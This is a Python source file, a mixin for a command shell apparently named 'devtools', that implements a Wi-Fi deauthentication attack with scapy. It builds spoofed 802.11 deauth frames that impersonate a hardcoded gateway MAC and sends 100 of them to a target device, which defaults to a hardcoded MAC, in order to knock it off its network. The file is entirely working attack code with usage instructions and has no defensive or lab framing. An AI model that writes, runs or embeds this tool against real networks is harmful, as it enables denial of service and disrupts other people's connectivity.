from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp


class DeauthCommands:
    """
    Mixin class providing Wi-Fi deauthentication attack commands.

    Intended to be combined with cmd.Cmd via multiple inheritance.
    Requires a monitor-mode interface (wlan0mon) and root/admin privileges.
    """

    def do_deauth(self, arg: str) -> None:
        """
        Send 802.11 deauthentication packets to kick a device off a network.

        Constructs a spoofed Dot11 deauth frame using the target and gateway
        MAC addresses, then sends 100 packets at 0.1s intervals over the
        monitor-mode interface (wlan0mon).

        Usage:
            deauth                        # uses default hardcoded target MAC
            deauth <target_mac>           # e.g. deauth aa:bb:cc:dd:ee:ff

        Args:
            arg (str): Target device MAC address. If empty, falls back to
                       the hardcoded default "00:ae:fa:81:e2:5e".

        Requirements:
            - Wireless interface must be in monitor mode (wlan0mon)
            - Must be run with Administrator / root privileges
            - Npcap (Windows) or libpcap (Linux) must be installed

        Example:
            devtools>> deauth aa:bb:cc:dd:ee:ff
        """
        target_mac = arg if arg else "00:ae:fa:81:e2:5e"
        gateway_mac = "e8:94:f6:c4:97:3f"

        print(f"[*] Sending 100 deauth packets to {target_mac}...")

        # Build the deauth frame: RadioTap header / Dot11 frame / Deauth body
        dot11 = Dot11(addr1=target_mac, addr2=gateway_mac, addr3=gateway_mac)
        packet = RadioTap() / dot11 / Dot11Deauth(reason=7)

        try:
            sendp(packet, inter=0.1, count=100, iface="wlan0mon", verbose=1)
        except Exception as e:
            print(f"[!] Error: {e}")